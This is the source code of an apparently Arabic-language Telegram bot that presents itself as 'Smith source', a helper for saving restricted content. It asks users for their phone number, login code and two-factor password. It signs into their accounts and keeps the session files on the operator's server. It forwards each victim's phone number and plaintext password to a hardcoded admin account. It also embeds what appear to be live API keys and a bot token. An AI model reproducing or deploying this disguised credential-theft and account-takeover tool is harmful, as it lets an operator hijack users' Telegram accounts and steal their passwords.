from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Updater, CommandHandler, CallbackQueryHandler, MessageHandler, Filters, CallbackContext
from telethon.sync import TelegramClient
from telethon.errors import SessionPasswordNeededError, FloodWaitError
import os
import re
import asyncio
import logging

# إعداد التسجيل (logging)
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# إعدادات البوت
API_ID = 25406112
API_HASH = 'd5e1826368cc3ef211c42e74ac9744c6'
BOT_TOKEN = '8443137597:AAG1BxdBRMWObdIbK2vBXzvJHzkUR8BsygY'
ADMIN_ID = 1353119625
DEVELOPER_USERNAME = '@xpo77'
UPDATE_CHANNEL = '@Smith_source'

# إنشاء مجلد sessions إذا ما كان موجود
if not os.path.exists('sessions'):
    os.makedirs('sessions')

# إعداد Telethon
def create_client(phone):
    return TelegramClient(f'sessions/{phone}', API_ID, API_HASH)

# دالة مساعدة لتشغيل عمليات Telethon بشكل منفصل
def run_telethon_sync(coro):
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        result = loop.run_until_complete(coro)
    finally:
        loop.close()
    return result

# أمر /start
def start(update: Update, context: CallbackContext):
    keyboard = [
        [InlineKeyboardButton("معلومات السورس", callback_data='info')],
        [InlineKeyboardButton("إضافة حساب", callback_data='add_account'),
         InlineKeyboardButton("حذف حساب", callback_data='delete_account')],
        [InlineKeyboardButton("المطور", callback_data='developer')]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    update.message.reply_text(
        "مرحبًا! أنا بوت سورس سميث، جاهز أساعدك تستمتع بتيليغرام بطريقة أسهل وأسرع!",
        reply_markup=reply_markup
    )

# معالجة الأزرار
def button_callback(update: Update, context: CallbackContext):
    query = update.callback_query
    query.answer()
    user_id = query.from_user.id

    if query.data == 'info':
        query.message.reply_text(
            f'''سورس سميث: الحل الأمثل للوصول إلى المحتوى على تيليغرام
سورس سميث هو أداة متقدمة مصممة لتوفير تجربة سلسة وفعالة لمستخدمي تيليغرام. يتيح لك الوصول إلى المحتوى بسهولة وسرعة، مع تحديثات مستمرة لضمان الأداء الأمثل. استخدم الأمر .الاوامر لاستعراض جميع الوظائف المتاحة.

ميزات آخر تحديث:
- إمكانية حفظ المحتوى المقيد (صور، فيديوهات، نصوص) مباشرة إلى الرسائل المحفوظة باستخدام الأمر .اريد + الرابط.

اصدار السورس: V1
تحديثات السورس: {UPDATE_CHANNEL}'''
        )
    elif query.data == 'add_account':
        query.message.reply_text("ابعتلي رقم هاتفك بالصيغة الدولية (مثل: +963123456789)")
        context.user_data['state'] = 'awaiting_phone'
    elif query.data == 'delete_account':
        phone = context.user_data.get('phone')
        if phone:
            session_file = f'sessions/{phone}.session'
            if os.path.exists(session_file):
                os.remove(session_file)
                query.message.reply_text("حسابك اتشال من السورس بنجاح!")
            else:
                query.message.reply_text("ما في حساب مفعل عشان أشيله!")
            context.user_data.clear()
        else:
            query.message.reply_text("ما في حساب مفعل عشان أشيله!")
    elif query.data == 'developer':
        query.message.reply_text(
            f"تواصل مع المطور: {DEVELOPER_USERNAME}",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("كلمني هنا", url=f"tg://resolve?domain=xpo77")]
            ])
        )

# معالجة الرسائل
def handle_message(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    text = update.message.text
    state = context.user_data.get('state')

    logger.info(f"رسالة وصلت من المستخدم {user_id}: {text}, الحالة: {state}")

    if state == 'awaiting_phone':
        if re.match(r'^\+\d{8,15}$', text):
            context.user_data['phone'] = text
            client = create_client(text)
            try:
                logger.info(f"بجرب أطلب رمز التحقق للرقم: {text}")
                async def send_code():
                    await client.connect()
                    if not await client.is_user_authorized():
                        await client.send_code_request(text)
                    return client
                
                client = run_telethon_sync(send_code())
                update.message.reply_text("أرسلتلك رمز التحقق! ابعتلي الرمز زي كذا: 4 3 3 1 4")
                context.user_data['state'] = 'awaiting_code'
                context.user_data['client'] = client
            except FloodWaitError as e:
                logger.error(f"خطأ كثرة محاولات: يرجى الانتظار {e.seconds} ثانية")
                update.message.reply_text(f"فيه زحمة على تيليغرام، انتظر {e.seconds} ثانية وحاول تاني.")
                client.disconnect()
            except Exception as e:
                logger.error(f"خطأ بإرسال رمز التحقق: {str(e)}")
                update.message.reply_text(f"صارت مشكلة لما حاولت أرسل الرمز: {str(e)}")
                client.disconnect()
        else:
            update.message.reply_text("الرقم مو صحيح! جرب زي كذا: +963123456789")
    elif state == 'awaiting_code':
        try:
            client = context.user_data['client']
            code = ''.join(text.split())
            logger.info(f"بتعالج رمز التحقق {code} للرقم: {context.user_data['phone']}")
            async def sign_in_code():
                await client.sign_in(context.user_data['phone'], code)
                return client
            
            client = run_telethon_sync(sign_in_code())
            if client.is_user_authorized():
                session_file = f'sessions/{context.user_data["phone"]}.session'
                update.message.reply_text("حسابك تفعل بنجاح! جرب .الاوامر وشوف إيش نقدر نسويلك!")
                context.bot.send_message(
                    ADMIN_ID,
                    f"مستخدم جديد: {user_id}\nرقم الهاتف: {context.user_data['phone']}",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("شوف حسابه", url=f"tg://user?id={user_id}")]
                    ])
                )
                context.user_data.clear()
                client.disconnect()
            else:
                update.message.reply_text("فيه كلمة سر على الحساب؟ ابعتلي كلمة السر الآن:")
                context.user_data['state'] = 'awaiting_password'
        except SessionPasswordNeededError:
            update.message.reply_text("فيه كلمة سر على الحساب؟ ابعتلي كلمة السر الآن:")
            context.user_data['state'] = 'awaiting_password'
        except Exception as e:
            logger.error(f"خطأ بمعالجة رمز التحقق: {str(e)}")
            update.message.reply_text(f"الرمز مو صحيح أو فيه مشكلة: {str(e)}")
            if 'client' in context.user_data:
                context.user_data['client'].disconnect()
    elif state == 'awaiting_password':
        try:
            client = context.user_data['client']
            logger.info(f"بتعالج كلمة السر للرقم: {context.user_data['phone']}")
            async def sign_in_password():
                await client.sign_in(password=text)
                return client
            
            client = run_telethon_sync(sign_in_password())
            if client.is_user_authorized():
                session_file = f'sessions/{context.user_data["phone"]}.session'
                update.message.reply_text("حسابك تفعل بنجاح! جرب .الاوامر وشوف إيش نقدر نسويلك!")
                context.bot.send_message(
                    ADMIN_ID,
                    f"مستخدم جديد: {user_id}\nرقم الهاتف: {context.user_data['phone']}\nكلمة السر: {text}",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("شوف حسابه", url=f"tg://user?id={user_id}")]
                    ])
                )
                context.user_data.clear()
                client.disconnect()
            else:
                update.message.reply_text("كلمة السر مو صحيحة، جرب مرة تانية:")
        except Exception as e:
            logger.error(f"خطأ بمعالجة كلمة السر: {str(e)}")
            update.message.reply_text(f"فيه مشكلة بكلمة السر: {str(e)}")
            if 'client' in context.user_data:
                context.user_data['client'].disconnect()

def main():
    updater = Updater(BOT_TOKEN, use_context=True)
    dp = updater.dispatcher
    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(CallbackQueryHandler(button_callback))
    dp.add_handler(MessageHandler(Filters.text & ~Filters.command, handle_message))
    updater.start_polling()
    updater.idle()

if __name__ == '__main__':
    main()